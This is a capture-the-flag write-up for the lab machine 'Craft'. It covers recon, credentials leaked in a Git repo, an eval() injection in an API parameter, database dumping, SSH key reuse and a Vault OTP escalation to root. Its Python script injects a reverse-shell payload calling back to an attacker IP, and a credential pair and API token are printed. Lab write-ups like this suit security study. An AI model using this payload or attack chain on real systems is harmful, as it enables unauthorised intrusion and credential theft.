---
publish: true
title: Craft
created: 2026-12-22T22:30:29.576Z
modified: 2026-12-31T05:15:57.051Z
---

![](<attachments/Pasted image 20261231001404.png>)

Initial Nmap Scan:
```
sudo nmap -sC -sV -Pn -oA nmap_scan 10.129.104.95
```

Nmap result:
```
PORT    STATE SERVICE  VERSION  
22/tcp  open  ssh      OpenSSH 7.4p1 Debian 10+deb9u6 (protocol 2.0)  
| ssh-hostkey:    
|   2048 bd:e7:6c:22:81:7a:db:3e:c0:f0:73:1d:f3:af:77:65 (RSA)  
|   256 82:b5:f9:d1:95:3b:6d:80:0f:35:91:86:2d:b3:d7:66 (ECDSA)  
|_  256 28:3b:26:18:ec:df:b3:36:85:9c:27:54:8d:8c:e1:33 (ED25519)  
443/tcp open  ssl/http nginx 1.15.8  
|_ssl-date: TLS randomness does not represent time  
| tls-alpn:    
|_  http/1.1  
| tls-nextprotoneg:    
|_  http/1.1  
|_http-server-header: nginx/1.15.8  
| ssl-cert: Subject: commonName=craft.htb/organizationName=Craft/stateOrProvinceName=NY/countryName=US  
| Not valid before: 2019-02-06T02:25:47  
|_Not valid after:  2020-06-20T02:25:47  
|_http-title: 400 The plain HTTP request was sent to HTTPS port  
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Of course, the most interesting service available to us is the webpage, which appears to also mention an API upon visiting it:
![1104](<attachments/Pasted image 20261222174701.png>)

Clicking around on these two buttons on the top right give us two other addresses:
![](<attachments/Pasted image 20261222174827.png>)
![](<attachments/Pasted image 20261222174845.png>)
![](<attachments/Pasted image 20261222174905.png>)

We will add them to our /etc/hosts file as so:
```
10.129.104.95	gogs.craft.htb api.craft.htb
```

These introduce us to the following pages:
![](<attachments/Pasted image 20261222175249.png>)

![](<attachments/Pasted image 20261222175558.png>)

Searching around these pages, I find a list of users on the https://gogs.craft.htb/explore/users page:
![](<attachments/Pasted image 20261222180046.png>)

Digging through each of these profiles, there is plenty of random commits from both ebachman and gilfoyle. Most importantly, Dinesh seems to have committed a testing script
![](<attachments/Pasted image 20261222181413.png>)

Upon inspecting it, we find a credential pair in the python file:
![](<attachments/Pasted image 20261222181454.png>)

We actually see that he later deletes the credential pair:
![](<attachments/Pasted image 20261222181759.png>)

Browsing to the link (https://api.craft.htb/api/auth/login) that was preceding the credential pair gives us a login form, we then receive a token when using the credentials we found.

![](<attachments/Pasted image 20261222181653.png>)


We can go back to the api.craft.htb section and use the various HTTP verbs to enumerate information on the backend or look for any abusable parameters. We intercept a post request and injection our token into it, that way we can test the parameters in it while being authenticated:

```
X-Craft-API-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZGluZXNoIiwiZXhwIjoxNzk3OTgzMjI1fQ._QMlXeazIRzISe6TtECMDzB6IzmGaEHrmfI24Sg8kJU
```

![](<attachments/Pasted image 20261222184542.png>)

Looking back at the source code of the API, we come across some of the parameters we are using above. The "abv" parameter in particular seems to be passing through an eval expression:
![](<attachments/Pasted image 20261222190217.png>)


An easier way to actually do this would be just to download the original test script we found. You'll see that the comparison puts our input in place of '%s' which is getting evaluated to be greater than 1. The issue with using an eval expression here is that it has to execute the expression in order to do a comparison. Whatever we put here should execute as apart of the validation process.

I figured we could just use the testing script that we found the credentials in earlier, which I will paste below:

```python
#!/usr/bin/env python  
  
import requests  
import json  
  
response = requests.get('https://api.craft.htb/api/auth/login',  auth=('dinesh', '4aUh0A8PbVJxgd'), verify=False)  
json_response = json.loads(response.text)  
token =  json_response['token']  
  
headers = { 'X-Craft-API-Token': token, 'Content-Type': 'application/json'  }  
  
# make sure token is valid  
response = requests.get('https://api.craft.htb/api/auth/check', headers=headers, verify=False)  
print(response.text)  
  
# create a sample brew with bogus ABV... should fail.  
  
print("Create bogus ABV brew")  
brew_dict = {}  
brew_dict['abv'] = '__import__("os").popen("python -c \'import socket,subprocess,os;s=socket.socket();s.connect((\\"10.10.16.212\\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\\"/bin/sh\\",\\"-i\\"])\'").read()'  
brew_dict['name'] = 'bullshit'  
brew_dict['brewer'] = 'bullshit'  
brew_dict['style'] = 'bullshit'  
  
json_data = json.dumps(brew_dict)  
response = requests.post('https://api.craft.htb/api/brew/', headers=headers, data=json_data, verify=False)  
print(response.text)  
  
  
# create a sample brew with real ABV... should succeed.  
print("Create real ABV brew")  
brew_dict = {}  
brew_dict['abv'] = '0.15'  
brew_dict['name'] = 'bullshit'  
brew_dict['brewer'] = 'bullshit'  
brew_dict['style'] = 'bullshit'  
  
json_data = json.dumps(brew_dict)  
response = requests.post('https://api.craft.htb/api/brew/', headers=headers, data=json_data, verify=False)  
print(response.text)
```

Inserting the malicious command into the 'abv' parameter we deemed vulnerable gets us our shell:

```
python3 authscript
```

![](<attachments/Pasted image 20261222190833.png>)

Going back to the repository just to make sure I hadn't missed anything else prior to our initial access, I noticed a settings.py file in the .gitignore file

![](<attachments/Pasted image 20261222193511.png>)

Which, of course, when i listed the contents at the app location on the reverse shell I received, it was available for us to read. 

![](<attachments/Pasted image 20261222193618.png>)

Like in our other enumeration, there is a testing file against this as well that we can use, then inject our malicious commands inside of it:

![](<attachments/Pasted image 20261222194256.png>)

Since this is living on the host and we didn't seem to be able to enumerate this existing externally, we will attempt to run a malicious version of it on the host rather than on our attack box. In our reverse shell, we can use
Vim to edit the file.

```
vi dbtest.py
```

We edit "result=" to be "result = cursor.fetchall()" rather than "cursor.fetchone()" to see much more per query.

listing the other tables with "SHOW TABLES FROM craft;" gets us the following output:

```
[{'Tables_in_craft': 'brew'}, {'Tables_in_craft': 'user'}]
```

Enumerating the columns retrieves the following information, which includes usernames and passwords:
```
[{'Field': 'id', 'Type': 'int(11)', 'Null': 'NO', 'Key': 'PRI', 'Default': None, 'Extra': 'auto_increment'}, {'Field': 'username', 'Type': 'varchar(45)', 'Null': 'YES', 'Key': '', 'Default': None, 'Extra': ''}, {'Field': 'password', 'Type': 'varchar(100)', 'Null': 'YES', 'Key': '', 'Default': None, 'Extra': ''}]
```

Changing our query to "SELECT username, password FROM user;" gives us what we are looking for:

```
[{'username': 'dinesh', 'password': '<SNIP>'}, {'username': 'ebachman', 'password': '<SNIP>'}, {'username': 'gilfoyle', 'password': '<SNIP>'}]
```

Gilfoyle's credentials did appear to work on gogs.craft.htb
![](<attachments/Pasted image 20261222202504.png>)
![1073](<attachments/Pasted image 20261222202525.png>)

Heading to our profile reveals another repository:
![](<attachments/Pasted image 20261222202629.png>)

Most interestingly, there appears to be a folder here containing an ssh key:
![](<attachments/Pasted image 20261222202709.png>)![](<attachments/Pasted image 20261222202722.png>)

Copying the id_rsa file down and using it to authenticate over SSH worked sucessfully (Following the steps below)

```
chmod 600 gilfoyle_id_rsa
```

```
ssh gilfoyle@10.129.104.95 -i gilfoyle_id_rsa
```

Enter the password we have already seen as the passphrase for the key, and we are in for our first flag

![](<attachments/Pasted image 20261222203106.png>)

Listing all the available files as I usually do, I notice a .vault-token:
![](<attachments/Pasted image 20261223175328.png>)

When running linpeas, it appears the environment is configured for this service
![](<attachments/Pasted image 20261223175524.png>)

on the host, we will enumerate the vault service to see if we can generate or retrieve a token for the root user:
```
vault token lookup
```

![](<attachments/Pasted image 20261223180022.png>)

```
vault read ssh/roles/root_otp
```
![](<attachments/Pasted image 20261223180111.png>)


```
vault write ssh/creds/root_otp ip=127.0.0.1
```

![](<attachments/Pasted image 20261223180122.png>)

With this new token, we ssh to the localhost and use it as our password

```
ssh root@127.0.0.1
```

And that gets us our final flag!
![](<attachments/Pasted image 20261223180328.png>)